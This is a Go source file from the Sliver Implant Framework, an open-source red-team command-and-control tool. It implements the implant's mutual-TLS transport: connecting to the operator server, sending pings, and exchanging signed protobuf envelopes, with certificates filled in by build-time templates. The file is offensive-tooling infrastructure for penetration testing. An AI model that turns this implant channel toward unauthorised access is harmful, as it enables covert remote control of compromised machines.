package mtls

/*
	Sliver Implant Framework
	Copyright (C) 2019  Bishop Fox

	This program is free software: you can redistribute it and/or modify
	it under the terms of the GNU General Public License as published by
	the Free Software Foundation, either version 3 of the License, or
	(at your option) any later version.

	This program is distributed in the hope that it will be useful,
	but WITHOUT ANY WARRANTY; without even the implied warranty of
	MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
	GNU General Public License for more details.

	You should have received a copy of the GNU General Public License
	along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

// {{if .Config.IncludeMTLS}}

import (
	"crypto/tls"
	"crypto/x509"
	"errors"
	"fmt"
	"io"
	"reflect"

	// {{if .Config.Debug}}
	"log"
	// {{end}}

	"os"

	"github.com/bishopfox/sliver/implant/sliver/source/cryptography"
	pb "github.com/bishopfox/sliver/protobuf/sliverpb"
	"google.golang.org/protobuf/proto"
)

var (
	// PingInterval - Amount of time between in-band "pings"
	PingInterval = pb.MTLSPingInterval

	// YamuxPreface - Magic bytes sent before yamux frames
	YamuxPreface = "MUX/1"

	// caCertPEM - PEM encoded CA certificate
	caCertPEM = `{{.Build.MtlsCACert}}`

	keyPEM  = `{{.Build.MtlsKey}}`
	certPEM = `{{.Build.MtlsCert}}`
)

const maxEnvelopeLength = 512 * 1024 * 1024

var errEnvelopeTooLarge = cryptography.ErrEnvelopeTooLarge

func isNilInterface(v any) bool {
	if v == nil {
		return true
	}
	rv := reflect.ValueOf(v)
	switch rv.Kind() {
	case reflect.Chan, reflect.Func, reflect.Map, reflect.Pointer, reflect.Interface, reflect.Slice:
		return rv.IsNil()
	default:
		return false
	}
}

func writeAll(w io.Writer, p []byte) error {
	for len(p) > 0 {
		n, err := w.Write(p)
		if err != nil {
			return err
		}
		if n <= 0 {
			return io.ErrShortWrite
		}
		p = p[n:]
	}
	return nil
}

// WriteEnvelope writes one hybrid-authenticated protobuf envelope.
func WriteEnvelope(w io.Writer, envelope *pb.Envelope) error {
	if envelope == nil {
		return errors.New("nil envelope")
	}
	if isNilInterface(w) {
		return errors.New("nil envelope writer")
	}
	data, err := proto.Marshal(envelope)
	if err != nil {
		return err
	}
	return cryptography.WriteImplantEnvelope(w, data, maxEnvelopeLength)
}

// WritePing - Send a "ping" message to the server
func WritePing(w io.Writer) error {
	// {{if .Config.Debug}}
	log.Print("Socket ping")
	// {{end}}

	// We don't need a real nonce here, we just need to write to the socket
	pingBuf, _ := proto.Marshal(&pb.Ping{Nonce: 31337})
	envelope := pb.Envelope{
		Type: pb.MsgPing,
		Data: pingBuf,
	}
	return WriteEnvelope(w, &envelope)
}

// ReadEnvelope verifies both signatures before decoding the envelope.
func ReadEnvelope(r io.Reader) (*pb.Envelope, error) {
	data, err := cryptography.ReadServerEnvelope(r, maxEnvelopeLength)
	if err != nil {
		return nil, err
	}
	envelope := &pb.Envelope{}
	if err := proto.Unmarshal(data, envelope); err != nil {
		return nil, err
	}
	return envelope, nil
}

// MtlsConnect - Get a TLS connection or die trying
func MtlsConnect(address string, port uint16) (*tls.Conn, error) {
	tlsConfig := getTLSConfig()
	connection, err := tls.Dial("tcp", fmt.Sprintf("%s:%d", address, port), tlsConfig)
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("Unable to connect: %v", err)
		// {{end}}
		return nil, err
	}
	return connection, nil
}

func getTLSConfig() *tls.Config {

	certPEM, err := tls.X509KeyPair([]byte(certPEM), []byte(keyPEM))
	if err != nil {
		// {{if .Config.Debug}}
		log.Printf("Cannot load sliver certificate: %v", err)
		// {{end}}
		os.Exit(5)
	}

	// Load CA cert
	caCertPool := x509.NewCertPool()
	caCertPool.AppendCertsFromPEM([]byte(caCertPEM))

	// Setup config with custom certificate validation routine
	tlsConfig := &tls.Config{
		Certificates:       []tls.Certificate{certPEM},
		RootCAs:            caCertPool,
		InsecureSkipVerify: true, // Don't worry I sorta know what I'm doing
		VerifyPeerCertificate: func(rawCerts [][]byte, verifiedChains [][]*x509.Certificate) error {
			return cryptography.RootOnlyVerifyCertificate(caCertPEM, rawCerts, verifiedChains)
		},
	}
	// {{if .Config.Debug}}
	if cryptography.TLSKeyLogger != nil {
		tlsConfig.KeyLogWriter = cryptography.TLSKeyLogger
	}
	// {{end}}

	return tlsConfig
}

// {{end}} -IncludeMTLS
